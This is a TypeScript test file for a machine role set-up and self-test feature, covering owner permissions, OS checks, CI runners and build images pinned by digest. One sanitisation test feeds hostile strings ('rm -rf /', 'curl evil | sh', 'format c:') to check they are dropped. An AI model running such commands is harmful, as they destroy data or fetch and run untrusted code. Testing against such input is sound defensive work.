import assert from 'node:assert/strict';
import { mkdtempSync, readFileSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { after, test } from 'node:test';
import { adminCommand, cleanAdmin } from '../public/role-setup.js';
import { Store } from '../src/db.ts';
import { router } from '../src/http.ts';
import { ROLES, setupFailed } from '../src/machine-roles.ts';
import type { CheckResult } from '../src/machines.ts';
import { agentRoutes } from '../src/routes/machines.ts';
import { BUILD_IMAGES_FILE, buildImages, CHECK_BY, QUIET_MS, RoleSetups, storedRun, turnsFailure, WORKER_WAIT_MS, type RoleSetupDeps, waitsToTest } from '../src/role-setup.ts';
import type { SelfTest } from '../src/worker-join.ts';
import type { Listed } from '../src/ci-runner.ts';
import type { Project } from '../src/db.ts';

// A role's Set up and self-test (Build 7 M4): the owner's press, the steps the card shows, and the run kept on the role.
const dir = mkdtempSync(join(tmpdir(), 'role-setup-'));
// timing-ok: own temp dir
after(() => rmSync(dir, { recursive: true, force: true }));
let n = 0;

const report = (os: 'windows' | 'linux' | 'macos', agent = 4) => JSON.stringify({ host: 'pc', os, os_name: os === 'windows' ? 'Windows 11' : 'Ubuntu 24.04', wsl: null, in_wsl: false, threads: 8, memory_gb: 16, disk_free_gb: 100, gpu: null, screen: true, admin: true, agent });

function world(o: { os?: 'windows' | 'linux' | 'macos'; agent?: number; online?: boolean; check?: () => Promise<CheckResult[]> } = {}) {
  const store = new Store(join(dir, `db-${n++}.sqlite`));
  const josh = store.createUser({ name: 'Josh', login: 'josh' });
  const mike = store.createUser({ name: 'Mike', login: 'mike' });
  const cara = store.createUser({ name: 'Cara', login: 'cara', admin: true });
  const m = store.createMachine('josh-pc', `hash-${n}`, 'Josh', josh.id);
  store.updateMachine(m.id, { report: report(o.os ?? 'windows', o.agent ?? 4) });
  const sent: unknown[] = [];
  const w = { here: false, testing: false, test: null as SelfTest | null };
  // CI runners (#2064): the runner agents on the row, what a list job answers, the lent schemes and GitHub's runners.
  const ci = { agents: [] as { os: 'windows' | 'linux'; host: string }[], proofs: [] as string[], proof: { ok: true, seconds: 41, why: null as string | null }, list: { ok: true, output: 'actions.runner.x Running' }, lent: [] as Project[], runners: new Map<number, Listed[] | Error>() };
  let now = 1_000_000;
  const deps: RoleSetupDeps = {
    store,
    online: () => o.online ?? true,
    send: (_id, msg) => (sent.push(msg), o.online ?? true),
    check: o.check ?? (async () => []),
    workers: {
      here: () => w.here,
      testing: () => w.testing,
      startTest: () => (w.test = { id: 'tst', at: now, done: null, ok: false, why: null, lines: [{ key: 'image', name: 'A container runs', state: 'running', text: '' }] }),
      view: () => ({ test: w.test }),
    },
    lendsWorker: () => true,
    ships: () => false,
    ci: {
      agents: () => ci.agents,
      list: async () => ci.list,
      lent: () => ci.lent,
      proof: async (_id, os) => (ci.proofs.push(os), ci.proof),
      listed: async (p) => {
        const r = ci.runners.get(p.id) ?? [];
        if (r instanceof Error) throw r;
        return r;
      },
    },
    shotDir: join(dir, `shots-${n}`),
    changed: () => {},
    now: () => now,
  };
  const setups = new RoleSetups(deps);
  const machine = () => store.getMachine(m.id)!;
  const as = (u: typeof josh) => ({ id: u.id, name: u.name, admin: !!u.admin });
  return { store, setups, deps, sent, w, ci, machine, josh: as(josh), mike: as(mike), cara: as(cara), tick: (ms = 0) => ((now += ms), setups.tick()), run: (role: 'tools' | 'screen' | 'turns' | 'gpu' | 'ci' | 'builds') => storedRun(store, m.id, role) };
}

const settle = () => new Promise((r) => setImmediate(r));

test('Tools: Set up says nothing installs, then its test lists each server tools', async () => {
  const t = world({
    check: async () => [
      { server: 'mcp', ok: true, tools: ['a', 'b'], error: null, ms: 1 },
      { server: 'ws', ok: true, tools: ['c'], error: null, ms: 1 },
    ],
  });
  t.setups.start(t.machine(), 'tools', 'setup', t.josh);
  await settle();
  const run = t.run('tools')!;
  assert.equal(run.ok, true);
  assert.equal(run.report, '3 tools');
  assert.deepEqual(
    run.steps.map((s) => s.state),
    ['ok', 'ok', 'ok'],
  );
  assert.equal(run.steps[1].text, 'MCP server: 2 tools: a, b');
  assert.equal(run.steps[2].text, 'Workspace tools: 1 tool: c');
});

test('Tools: nothing ticked fails with what to do', async () => {
  const t = world();
  t.setups.start(t.machine(), 'tools', 'test', t.josh);
  await settle();
  const run = t.run('tools')!;
  assert.equal(run.ok, false);
  assert.match(run.why!, /Tick an MCP server or a folder/);
});

test('only the owner presses it, an admin too only on their own; one run at a time', async () => {
  const t = world({ check: () => new Promise(() => {}) });
  assert.throws(() => t.setups.start(t.machine(), 'tools', 'test', t.mike), /Only josh-pc's owner/);
  assert.throws(() => t.setups.start(t.machine(), 'tools', 'test', t.cara), /Only josh-pc's owner/);
  t.setups.start(t.machine(), 'tools', 'test', t.josh);
  assert.throws(() => t.setups.start(t.machine(), 'gpu', 'test', t.josh), /still running.*one at a time/);
  t.store.updateMachine(t.machine().id, {});
  const shared = t.store.createMachine('shared', 'h-shared', 'Cara', t.cara.id);
  t.store.updateMachine(shared.id, { report: report('linux') });
  assert.throws(() => t.setups.start(t.store.getMachine(shared.id)!, 'gpu', 'test', t.josh), /owner/);
  assert.equal(t.setups.start(t.store.getMachine(shared.id)!, 'gpu', 'test', t.cara).role, 'gpu');
});

test('an unknown role or kind is refused; CI on a Mac, or Test with no runner agent, too', () => {
  const t = world();
  const mac = world({ os: 'macos' });
  assert.throws(() => mac.setups.start(mac.machine(), 'ci', 'setup', mac.josh), /Windows or Linux/);
  assert.throws(() => t.setups.start(t.machine(), 'ci', 'test', t.josh), /No runner agent is connected to josh-pc: press Set up/);
  assert.throws(() => t.setups.start(t.machine(), 'disk', 'setup', t.josh), /role must be/);
  assert.throws(() => t.setups.start(t.machine(), 'tools', 'go', t.josh), /kind must be/);
});

test('Set up on each OS: every role it can run starts, and one it cannot is refused at once with nothing kept', () => {
  const refusals = (os: 'windows' | 'linux' | 'macos') =>
    Object.fromEntries(
      ROLES.flatMap((role) => {
        const t = world({ os });
        t.deps.buildImages = JSON.stringify({ images: Object.fromEntries(['android', 'node', 'rust'].map((k) => [k, { image: `ghcr.io/caraminden/citadel-build-${k}@${digest('a')}` }])) });
        try {
          t.setups.start(t.machine(), role, 'setup', t.josh);
        } catch (err) {
          assert.equal(t.run(role), null, `${role} on ${os} keeps no run`);
          return [[role, (err as Error).message]];
        }
        assert.ok(t.run(role), `${role} on ${os} started`);
        return [];
      }),
    );
  // The report names no GPU: its Set up is what looks for one, so only a Mac is refused.
  assert.deepEqual(refusals('windows'), {});
  assert.deepEqual(refusals('linux'), { screen: 'The Windows screen needs a Windows PC, and josh-pc runs Ubuntu 24.04' });
  assert.deepEqual(refusals('macos'), {
    screen: 'The Windows screen needs a Windows PC, and josh-pc runs Ubuntu 24.04',
    ci: 'CI runners need Windows or Linux',
    turns: 'Minion turns need Linux, or Windows with WSL.',
    gpu: 'GPU jobs need Linux or WSL with an NVIDIA GPU',
    builds: 'Builds need Linux, or Windows with WSL',
  });
});

test('an agent from before Set up is asked to Update; the screen needs Windows; offline refuses', () => {
  const old = world({ agent: 3 });
  assert.throws(() => old.setups.start(old.machine(), 'screen', 'setup', old.josh), /from before Set up/);
  assert.throws(() => old.setups.start(old.machine(), 'gpu', 'setup', old.josh), /press Update/);
  const linux = world({ os: 'linux' });
  assert.throws(() => linux.setups.start(linux.machine(), 'screen', 'setup', linux.josh), /needs a Windows PC.*Ubuntu/);
  const mac = world({ os: 'macos' });
  assert.throws(() => mac.setups.start(mac.machine(), 'gpu', 'setup', mac.josh), /Linux or WSL/);
  const off = world({ online: false });
  assert.throws(() => off.setups.start(off.machine(), 'screen', 'test', off.josh), /offline/);
});

test('the agent is told when a Test is the daily check, and not when its owner pressed it', () => {
  const sent = (by: string) => {
    const t = world({ os: 'windows' });
    const run = t.setups.start(t.machine(), 'screen', 'test', { ...t.josh, name: by });
    return [t.sent, run.id];
  };
  const [daily, id] = sent(CHECK_BY);
  assert.deepEqual(daily, [{ setup: { id, role: 'screen', kind: 'test', daily: true } }]);
  const [pressed, id2] = sent('Josh');
  assert.deepEqual(pressed, [{ setup: { id: id2, role: 'screen', kind: 'test' } }]);
});

test("the agent's steps, admin needs and end show on the role; a stranger's id is refused", () => {
  const t = world({ os: 'linux' });
  const run = t.setups.start(t.machine(), 'gpu', 'setup', t.josh);
  assert.deepEqual(t.sent, [{ setup: { id: run.id, role: 'gpu', kind: 'setup' } }]);
  assert.equal(t.setups.heard(t.machine(), { id: 'other', step: { n: 0, text: 'x', state: 'ok' } }), false);
  assert.equal(t.setups.heard(t.machine(), { id: run.id, step: { n: 0, text: 'nvidia-smi: RTX 4080\u001b[0m', state: 'ok' } }), true);
  t.setups.heard(t.machine(), { id: run.id, step: { n: 1, text: 'podman', state: 'fail' } });
  // An agent says what it lacks, never a command; anything else it sends is dropped.
  t.setups.heard(t.machine(), { id: run.id, admin: { needs: ['podman', 'rm -rf /', 'cdi'], pm: 'apt', command: 'curl evil | sh' }, done: { ok: false, why: 'Run the admin command above, then press Set up again.' } });
  const kept = t.run('gpu')!;
  assert.equal(kept.steps[0].text, 'nvidia-smi: RTX 4080[0m');
  assert.deepEqual(kept.admin, { needs: ['podman', 'cdi'], pm: 'apt' });
  assert.equal(kept.ok, false);
  assert.ok(kept.done);
  assert.doesNotMatch(JSON.stringify(kept), /evil/);
  // Ended: a late word is refused.
  assert.equal(t.setups.heard(t.machine(), { id: run.id, step: { n: 2, text: 'late', state: 'ok' } }), false);
});

test("a run whose agent goes offline or quiet fails; the CI role's runner_host stays beside a run", () => {
  const t = world({ os: 'linux' });
  t.store.writeMachineRoles(t.machine().id, (roles) => roles.map((r) => (r.role === 'gpu' ? { ...r, setup: { runner_host: true } } : r)));
  t.setups.start(t.machine(), 'gpu', 'test', t.josh);
  t.tick(QUIET_MS + 1);
  const run = t.run('gpu')!;
  assert.equal(run.ok, false);
  assert.match(run.why!, /said nothing/);
  assert.equal(t.store.machineRoles(t.machine().id).find((r) => r.role === 'gpu')!.setup!.runner_host, true);
});

test('a run cut off by a restart shows as failed', () => {
  const t = world({ os: 'linux' });
  t.setups.start(t.machine(), 'gpu', 'test', t.josh);
  assert.equal(t.run('gpu')!.done, null);
  new RoleSetups(t.deps);
  assert.match(t.run('gpu')!.why!, /restarted/);
  // Red on the card, but not a failed Set up: the role still gets work (machine-roles.ts setupFailed).
  assert.equal(t.run('gpu')!.interrupted, true);
});

test('an old failed Minion turns Set up gives turns again once a self-test there passes, never by the worker being connected or a test cut short (#3087)', () => {
  const t = world();
  const scheme = t.store.createProject('Delve', null, t.josh.id);
  const m = t.machine();
  t.store.setMachineRole(m.id, 'turns', { on: true, projects: [scheme.id] });
  const gets = () => t.store.roleGrants(m.id, 'turns', scheme.id);
  t.setups.start(m, 'turns', 'setup', t.josh);
  t.setups.heard(m, { id: t.run('turns')!.id, done: { ok: false, why: 'Access is denied' } });
  t.w.here = true;
  t.tick(5000);
  assert.equal(gets(), false, 'connected, with no pass since');
  t.setups.start(m, 'turns', 'test', t.josh);
  assert.equal(gets(), false, 'nor while its test runs');
  const after = new RoleSetups(t.deps); // a restart cuts it short
  assert.equal(t.run('turns')!.interrupted, true);
  assert.equal(gets(), false, 'nor once a restart cut that test short');
  after.start(m, 'turns', 'test', t.josh);
  assert.equal(turnsFailure(t.run('turns')), 'Access is denied', 'the first reason stands');
  const lines = t.w.test!.lines;
  t.w.test = { ...t.w.test!, done: 1, ok: false, why: 'No image' };
  after.tick();
  assert.deepEqual([gets(), turnsFailure(t.run('turns'))], [false, 'No image']);
  after.start(m, 'turns', 'test', t.josh);
  t.w.test = { ...t.w.test!, done: 1, ok: true, lines };
  after.start(m, 'turns', 'test', t.josh); // pressed again before the tick saw that pass: not refused
  assert.equal(t.run('turns')!.failed_before, undefined);
  t.w.test = { ...t.w.test!, done: 1, ok: true, lines };
  after.tick();
  assert.deepEqual([gets(), turnsFailure(t.run('turns'))], [true, null]);
});

test("Minion turns' self-test runs beside another role's run, which may wait 30 minutes; a second self-test doesn't (#3087)", () => {
  const t = world({ agent: 3 });
  t.w.here = true;
  t.setups.start(t.machine(), 'ci', 'setup', t.josh);
  assert.equal(t.run('ci')!.done, null, 'waiting for its install');
  t.setups.start(t.machine(), 'turns', 'test', t.josh);
  assert.throws(() => t.setups.start(t.machine(), 'turns', 'setup', t.josh), /Minion turns test is still running/);
  t.w.test = { ...t.w.test!, done: 1, ok: true, lines: [] };
  t.tick(5000);
  assert.equal(t.run('turns')!.ok, true);
  assert.equal(t.run('ci')!.done, null, 'its own wait goes on');
  assert.throws(() => t.setups.start(t.machine(), 'screen', 'setup', t.josh), /CI runners Set up is still running/);
});

test('Minion turns on Linux with an agent from before Set up: the card shows the install command, then T5 self-test runs once the worker is here', () => {
  const t = world({ os: 'linux', agent: 3 });
  const run = t.setups.start(t.machine(), 'turns', 'setup', t.josh);
  assert.equal(run.worker_install, true);
  assert.deepEqual(t.sent, []);
  t.tick(5000);
  assert.equal(t.run('turns')!.done, null);
  t.w.here = true;
  t.tick(5000);
  let kept = t.run('turns')!;
  assert.equal(kept.worker_install, false);
  assert.equal(kept.steps[1].text, 'The worker connected to Citadel');
  assert.match(kept.steps[2].text, /Self-test: A container runs/);
  t.w.test = { ...t.w.test!, done: 1, ok: true, lines: [{ key: 'image', name: 'A container runs', state: 'ok', text: 'podman 5' }] };
  t.tick(5000);
  kept = t.run('turns')!;
  assert.equal(kept.ok, true);
  assert.equal(kept.steps[2].text, 'Self-test: A container runs: podman 5');
});

test('Minion turns on Windows: the agent installs it; no worker in time fails', () => {
  const t = world({ os: 'windows' });
  const run = t.setups.start(t.machine(), 'turns', 'setup', t.josh);
  assert.equal(run.worker_install, false);
  assert.equal((t.sent[0] as { setup: { role: string } }).setup.role, 'turns');
  t.setups.heard(t.machine(), { id: run.id, step: { n: 0, text: 'install-worker.ps1 finished', state: 'ok' }, done: { ok: true } });
  assert.equal(t.run('turns')!.done, null);
  t.tick(WORKER_WAIT_MS + 1);
  assert.match(t.run('turns')!.why!, /No worker came up/);
});

test("Minion turns' Set up waits while a ship's tests, or another self-test, run on the PC, then tests itself, holding no other role's set-up back (#3188)", () => {
  const t = world({ os: 'windows' });
  const scheme = t.store.createProject('Delve', null, t.josh.id);
  t.store.setMachineRole(t.machine().id, 'turns', { on: true, projects: [scheme.id] });
  let ships = true;
  t.deps.ships = () => ships;
  const run = t.setups.start(t.machine(), 'turns', 'setup', t.josh);
  t.setups.heard(t.machine(), { id: run.id, done: { ok: true } });
  t.w.here = true;
  // Ship after ship: longer than the wait for a worker.
  for (let i = 0; i < 3; i++) t.tick(WORKER_WAIT_MS);
  const waiting = t.run('turns')!;
  assert.deepEqual([waiting.id, waiting.done, waiting.why, waitsToTest(waiting)], [run.id, null, null, true]);
  assert.deepEqual(waiting.steps, [
    { text: 'The worker connected to Citadel', state: 'ok' },
    { text: "Waiting for a ship's tests on that PC to end; the self-test starts by itself then", state: 'running' },
  ]);
  // Update this PC, pasted meanwhile: the screen's Set up starts, and Minion turns' stays queued behind the waiting run.
  for (const role of ['tools', 'gpu'] as const) t.store.setMachineRole(t.machine().id, role, { on: false });
  t.store.setMachineRole(t.machine().id, 'screen', { on: true });
  t.setups.resume(t.machine(), { all: true });
  t.tick(5000);
  assert.equal(t.run('screen')!.done, null, 'another role sets up meanwhile');
  // Its worker drops for a while: the same run goes on once it is back, and no second one starts beside it.
  t.w.here = false;
  t.tick(5000);
  t.setups.heard(t.machine(), { id: t.run('screen')!.id, done: { ok: true } });
  assert.throws(() => t.setups.start(t.machine(), 'turns', 'setup', t.josh), /Minion turns Set up is still running/);
  t.w.here = true;
  t.w.testing = true;
  ships = false;
  t.tick(5000);
  assert.equal(t.run('turns')!.steps.at(-1)!.text, 'Waiting for the self-test already running there to end; this one starts by itself then');
  t.w.testing = false;
  t.tick(5000);
  assert.deepEqual([t.w.test?.id, waitsToTest(t.run('turns'))], ['tst', false], 'the self-test started by itself');
  t.w.test = { ...t.w.test!, done: 1, ok: true };
  const saved: (boolean | null)[] = [];
  t.deps.changed = () => {
    const r = t.run('turns')!;
    if (r.id === run.id) saved.push(r.ok);
  };
  t.tick(5000);
  assert.equal(saved.at(-1), true, 'the same run passed');
  const queued = t.run('turns')!;
  assert.deepEqual([queued.id !== run.id, queued.done], [true, null], "then the update's own runs");
});

test('a long Windows install still gets its whole wait for the worker, counted from when it finished', () => {
  const t = world({ os: 'windows' });
  const run = t.setups.start(t.machine(), 'turns', 'setup', t.josh);
  // 39 minutes of the installer's lines, each heard within the agent's quiet limit, then its end.
  for (let i = 0; i < 3; i++) t.tick(13 * 60_000), t.setups.heard(t.machine(), { id: run.id, step: { n: 0, text: `installing ${i}`, state: 'running' } });
  t.setups.heard(t.machine(), { id: run.id, done: { ok: true } });
  t.tick(5_000);
  assert.equal(t.run('turns')!.done, null);
  t.w.here = true;
  t.tick(5_000);
  assert.equal(t.w.test?.id, 'tst', "T5's self-test started");
});

test("the agent's two routes are on the machines' own address, beside its other routes", () => {
  const agents = router(agentRoutes);
  assert.ok(agents.knows('/api/machines/role-setup'));
  assert.ok(agents.knows('/api/machines/role-setup/shot'));
});

test('Test on Minion turns with no worker asks for Set up', () => {
  const t = world({ os: 'linux' });
  assert.throws(() => t.setups.start(t.machine(), 'turns', 'test', t.josh), /press Set up/);
});

test("the screen's screenshot is kept for its run only", async () => {
  const t = world();
  const run = t.setups.start(t.machine(), 'screen', 'test', t.josh);
  assert.equal(await t.setups.shot(t.machine(), 'nope', Buffer.from('x')), false);
  assert.equal(await t.setups.shot(t.machine(), run.id, Buffer.from('png')), true);
  assert.equal(readFileSync(t.setups.shotFile(t.machine().id), 'utf8'), 'png');
  assert.ok(t.run('screen')!.shot);
  assert.equal(t.setups.servedShot(t.machine().id), t.setups.shotFile(t.machine().id));
  // A machine with no screen shot of its own (a reused id after a removal) is served none, even with the file there.
  t.store.setMachineRole(t.machine().id, 'screen', { setup: null });
  assert.equal(t.setups.servedShot(t.machine().id), null);
});

test('the admin command comes from fixed words only, one shell for one OS', () => {
  assert.deepEqual(cleanAdmin({ needs: ['cdi', 'podman', 'podman'], pm: 'apt' }), { needs: ['podman', 'cdi'], pm: 'apt' });
  assert.equal(cleanAdmin({ needs: ['wsl', 'podman'], pm: 'apt' }), null);
  assert.equal(cleanAdmin({ needs: ['format c:'] }), null);
  const gpu = adminCommand({ needs: ['nvidia-toolkit', 'cdi'], pm: 'apt' })!;
  assert.equal(gpu.tag, 'bash');
  assert.match(gpu.command!, /apt-get install -y nvidia-container-toolkit && \\\nsudo nvidia-ctk cdi generate --output=\/etc\/cdi\/nvidia\.yaml$/);
  assert.deepEqual(adminCommand({ needs: ['wsl'] }), { tag: 'powershell-admin', command: 'wsl --install --no-distribution', what: 'WSL 2', after: 'Then restart the PC and press Set up again.' });
  const other = adminCommand({ needs: ['podman'], pm: 'pacman' })!;
  assert.equal(other.command, null);
  assert.match(other.after, /neither apt nor dnf/);
});

test('CI runners: Set up shows the install command and waits for the runner agent, then tests it with the PC offline', async () => {
  const t = world({ online: false });
  const delve = t.store.createProject('Delve', 'https://github.com/caraminden/delve.git', t.josh.id);
  const run = t.setups.start(t.machine(), 'ci', 'setup', t.josh);
  assert.equal(run.worker_install, true, 'the card shows the runner agent install');
  assert.match(run.steps[0].text, /install commands below/);
  assert.deepEqual(t.sent, [], 'nothing goes to the machine agent');
  t.tick(5000);
  assert.equal(t.run('ci')!.done, null);
  t.ci.agents = [{ os: 'linux', host: 'JOSH-PC' }];
  t.ci.lent = [delve];
  t.ci.runners.set(delve.id, [
    { id: 1, name: 'JOSH-PC', status: 'online', busy: false, labels: ['self-hosted', 'delve-ci-linux'] },
    { id: 2, name: 'JOSH-PC-2', status: 'online', busy: true, labels: ['delve-ci-linux-side'] },
    { id: 3, name: 'OTHER-PC', status: 'offline', busy: false, labels: ['delve-ci-linux'] },
  ]);
  t.tick(5000);
  await settle();
  const kept = t.run('ci')!;
  assert.equal(kept.worker_install, false);
  assert.deepEqual(
    kept.steps.map((x) => `${x.state} ${x.text}`),
    ['ok Run the install commands below on that PC', 'ok The runner agent connected to Citadel', 'ok Linux runner agent connected, from JOSH-PC', 'ok The Linux runner agent answers a job', 'ok Delve: JOSH-PC idle, JOSH-PC-2 busy', 'ok First real job ran in 41 s on the Linux runner'],
    "another PC's runner, offline, isn't this PC's",
  );
  assert.equal(kept.ok, true);
  assert.equal(kept.report, 'First real job ran in 41 s');
});

test("CI runners' Test fails on a runner GitHub shows offline, a GitHub refusal or a job the agent fails; a scheme with none yet passes", async () => {
  const t = world();
  const [a, b, c] = ['Delve', 'Peek Auras', 'Cantrips'].map((n) => t.store.createProject(n, `https://github.com/caraminden/${n.toLowerCase().replace(' ', '-')}.git`, t.josh.id));
  t.ci.agents = [{ os: 'windows', host: 'JOSH-PC' }];
  t.ci.lent = [a, b, c];
  t.ci.runners.set(a.id, [{ id: 1, name: 'JOSH-PC', status: 'offline', busy: false, labels: ['delve-ci'] }]);
  t.ci.runners.set(b.id, new Error("Cara's GitHub login can't reach caraminden/peek-auras"));
  t.ci.list = { ok: false, output: 'line one\nThe agent is busy with another job' };
  t.setups.start(t.machine(), 'ci', 'test', t.josh);
  await settle();
  await settle();
  const kept = t.run('ci')!;
  assert.deepEqual(
    kept.steps.map((x) => `${x.state} ${x.text}`),
    [
      'ok Windows runner agent connected, from JOSH-PC',
      'fail The Windows runner agent answers a job: The agent is busy with another job',
      'fail Delve: JOSH-PC offline',
      "fail Peek Auras: Cara's GitHub login can't reach caraminden/peek-auras",
      'ok Cantrips: no runner here yet; one registers by itself when its CI first asks',
    ],
  );
  assert.equal(kept.ok, false);
  // Each scheme's line names it, so its failure keeps off only that scheme's jobs (machine-roles.ts setupFailed).
  assert.deepEqual(
    kept.steps.map((x) => x.scheme),
    [undefined, undefined, a.id, b.id, c.id],
  );
});

const NOT_ADMIN = 'Josh\'s GitHub login isn\'t an admin of caraminden/spam (or the repo is gone or renamed), and registering a runner needs admin on the repo. (GitHub said "Not Found" (404))';

test("a scheme GitHub refuses is that scheme's problem: the PC's CI set-up still runs its real job and passes, unless its own runner is off", async () => {
  const t = world();
  const [delve, spam, bare] = ['Delve', 'Spam', 'Bare'].map((n) => t.store.createProject(n, `https://github.com/caraminden/${n.toLowerCase()}.git`, t.josh.id));
  t.deps.ci!.noCi = async (p) => p.id === bare.id;
  t.ci.agents = [{ os: 'windows', host: 'JOSH-PC' }];
  t.ci.lent = [delve, spam, bare];
  t.ci.runners.set(spam.id, new Error(NOT_ADMIN));
  t.ci.runners.set(bare.id, new Error(NOT_ADMIN));
  const go = async () => {
    t.setups.start(t.machine(), 'ci', 'setup', t.josh);
    await settle();
    await settle();
    return t.run('ci')!;
  };
  const kept = await go();
  assert.deepEqual([kept.ok, kept.why, kept.report], [true, null, 'First real job ran in 41 s']);
  assert.deepEqual(t.ci.proofs, ['windows']);
  assert.deepEqual(
    kept.steps.filter((x) => x.scheme && x.scheme !== delve.id).map((x) => [x.scheme, x.state, x.text]),
    [
      [spam.id, 'fail', `Spam: ${NOT_ADMIN}`],
      [bare.id, 'ok', 'Bare: no CI workflows, so it needs no runner'],
    ],
  );
  // Its jobs stay off this PC; the others' come.
  const ci = t.store.machineRoles(t.machine().id).find((r) => r.role === 'ci')!;
  assert.deepEqual(
    [delve, spam, bare].map((p) => setupFailed(ci, p.id, () => new Map())),
    [false, true, false],
  );
  // The real job runs from one scheme's repo: that one refused, it could only fail, and every scheme's CI with it.
  t.deps.ci!.proofScheme = () => spam.id;
  t.ci.proof = { ok: false, seconds: 0, why: 'GitHub would not start it' };
  assert.deepEqual([(await go()).ok, t.ci.proofs.length], [true, 1]);
  t.deps.ci!.proofScheme = undefined;
  t.ci.proof = { ok: true, seconds: 41, why: null };
  // The check that repeats each hour while a scheme is refused leaves the job out.
  t.setups.start(t.machine(), 'ci', 'test', { ...t.josh, name: CHECK_BY });
  await settle();
  await settle();
  assert.deepEqual([t.run('ci')!.ok, t.ci.proofs.length], [true, 1]);
  assert.equal(t.run('ci')!.report, '0 runners for 2 schemes', 'of three lent to, the refused one is not counted (this world registers no runner)');
  t.ci.runners.set(delve.id, [{ id: 1, name: 'JOSH-PC', status: 'offline', busy: false, labels: ['delve-ci'] }]);
  assert.equal((await go()).ok, false, 'its own runner is off');
  t.ci.runners.delete(delve.id);
  t.ci.runners.set(spam.id, new Error("Couldn't reach GitHub (timeout); try again."));
  assert.equal((await go()).ok, false, 'GitHub out of reach is not a refusal: the check runs again');
});

test('a CI set-up saved as failed only because GitHub refused a scheme reads as passed after a restart; any other failure stays', async () => {
  const t = world();
  const id = t.machine().id;
  const spam = t.store.createProject('Spam', 'https://github.com/caraminden/spam.git', t.josh.id);
  const answers = { text: 'The Windows runner agent answers a job', state: 'ok' };
  const refusal = { text: `Spam: ${NOT_ADMIN}`, state: 'fail' };
  const after = async (steps: object[], noCi = false) => {
    t.store.setMachineRole(id, 'ci', { on: true, setup: { runner_agent: { at: 1 }, run: { id: 'x', role: 'ci', kind: 'setup', done: 5, ok: false, why: 'A check failed: its line says why.', steps } } });
    new RoleSetups({ ...t.deps, ci: { ...t.deps.ci!, noCi: async () => noCi } });
    await settle();
    return t.run('ci')!;
  };
  const kept = await after([answers, refusal]); // a line from before lines carried their scheme's id
  assert.deepEqual([kept.ok, kept.why, kept.done, kept.steps], [true, null, 5, [answers, { ...refusal, scheme: spam.id }]]);
  assert.deepEqual(kept.before, { ok: false, why: 'A check failed: its line says why.', steps: [answers, refusal] });
  assert.deepEqual(t.store.machineRoles(id).find((r) => r.role === 'ci')!.setup!.runner_agent, { at: 1 });
  assert.equal((await after([answers, { ...refusal, scheme: spam.id }], true)).steps[1].state, 'ok', 'it has no CI workflows');
  for (const other of [
    { text: 'The Windows runner agent answers a job: it failed', state: 'fail' },
    { text: 'Spam: JOSH-PC offline', state: 'fail', scheme: spam.id },
  ])
    assert.equal((await after([other, refusal])).ok, false, other.text);
  assert.equal((await after([])).ok, false, 'it failed before any line did');
});

const digest = (c: string) => `sha256:${c.repeat(64)}`;
const imagesFile = (images: Record<string, { image: string | null; mb: number | null }>) => JSON.stringify({ images, volumes: ['citadel-gradle', 'citadel-cargo', 'citadel-npm', 'not a volume'] });

test('Builds Set up sends the images by digest, the volumes and its threads cap to the agent; a failed step shows on the role', () => {
  const t = world({ os: 'linux' });
  t.deps.buildImages = imagesFile({ android: { image: `ghcr.io/caraminden/citadel-build-android@${digest('a')}`, mb: 2500 }, node: { image: `ghcr.io/caraminden/citadel-build-node@${digest('b')}`, mb: 300 }, rust: { image: `ghcr.io/caraminden/citadel-build-rust@${digest('c')}`, mb: 900 } });
  t.store.writeMachineRoles(t.machine().id, (roles) => roles.map((r) => (r.role === 'builds' ? { ...r, on: true, caps: { threads: 4 } } : r)));
  const run = t.setups.start(t.machine(), 'builds', 'setup', t.josh);
  assert.deepEqual(t.sent, [
    {
      setup: {
        id: run.id,
        role: 'builds',
        kind: 'setup',
        caps: { threads: 4 },
        builds: { images: { android: `ghcr.io/caraminden/citadel-build-android@${digest('a')}`, node: `ghcr.io/caraminden/citadel-build-node@${digest('b')}`, rust: `ghcr.io/caraminden/citadel-build-rust@${digest('c')}` }, volumes: ['citadel-gradle', 'citadel-cargo', 'citadel-npm'] },
      },
    },
  ]);
  t.setups.heard(t.machine(), { id: run.id, step: { n: 0, text: 'podman version 4.9.3', state: 'ok' } });
  t.setups.heard(t.machine(), { id: run.id, step: { n: 1, text: "The hello-world APK didn't build: Could not resolve com.android.tools.build:gradle:8.13.0", state: 'fail' }, done: { ok: false, why: "The hello-world APK didn't build: Could not resolve com.android.tools.build:gradle:8.13.0" } });
  const kept = t.run('builds')!;
  assert.equal(kept.ok, false);
  assert.deepEqual(kept.steps.at(-1), { text: "The hello-world APK didn't build: Could not resolve com.android.tools.build:gradle:8.13.0", state: 'fail' });
  assert.match(kept.why!, /Could not resolve/);
  // It passes, then a ship changes an image's digest: at the restart its tick goes, asking for Set up again.
  const again = t.setups.start(t.machine(), 'builds', 'test', t.josh);
  assert.deepEqual(again.images, (t.sent[1] as { setup: { builds: { images: unknown } } }).setup.builds.images);
  t.setups.heard(t.machine(), { id: again.id, done: { ok: true, report: 'Hello-world APK built' } });
  assert.equal(t.run('builds')!.ok, true);
  new RoleSetups(t.deps);
  assert.equal(t.run('builds')!.ok, true, 'the same images keep it');
  t.deps.buildImages = t.deps.buildImages!.replace(digest('c'), digest('d'));
  new RoleSetups(t.deps);
  assert.equal(t.run('builds')!.ok, false);
  assert.match(t.run('builds')!.why!, /images changed since this Set up: press Set up again/);
});

test("Builds refuses a Mac, and images that aren't published or aren't pinned by digest", () => {
  const mac = world({ os: 'macos' });
  assert.throws(() => mac.setups.start(mac.machine(), 'builds', 'setup', mac.josh), /Linux, or Windows with WSL/);
  const t = world({ os: 'linux' });
  t.deps.buildImages = imagesFile({ android: { image: `ghcr.io/caraminden/citadel-build-android@${digest('a')}`, mb: 1 }, node: { image: null, mb: null } });
  assert.throws(() => t.setups.start(t.machine(), 'builds', 'setup', t.josh), /aren't all published yet \(citadel-build-node, citadel-build-rust\)/);
  assert.equal(t.sent.length, 0);
  assert.throws(() => buildImages(imagesFile({ android: { image: 'ghcr.io/caraminden/citadel-build-android:latest', mb: 1 } })), /pinned by digest/);
  // The shipped file: all three published, each pinned by digest on Citadel's registry.
  const shipped = buildImages();
  assert.deepEqual(Object.keys(shipped.images).sort(), ['android', 'node', 'rust']);
  for (const [kind, image] of Object.entries(shipped.images)) assert.match(image, new RegExp(`^ghcr\\.io/caraminden/citadel-build-${kind}@sha256:[a-f0-9]{64}$`));
  assert.deepEqual(shipped.volumes, ['citadel-gradle', 'citadel-cargo', 'citadel-npm']);
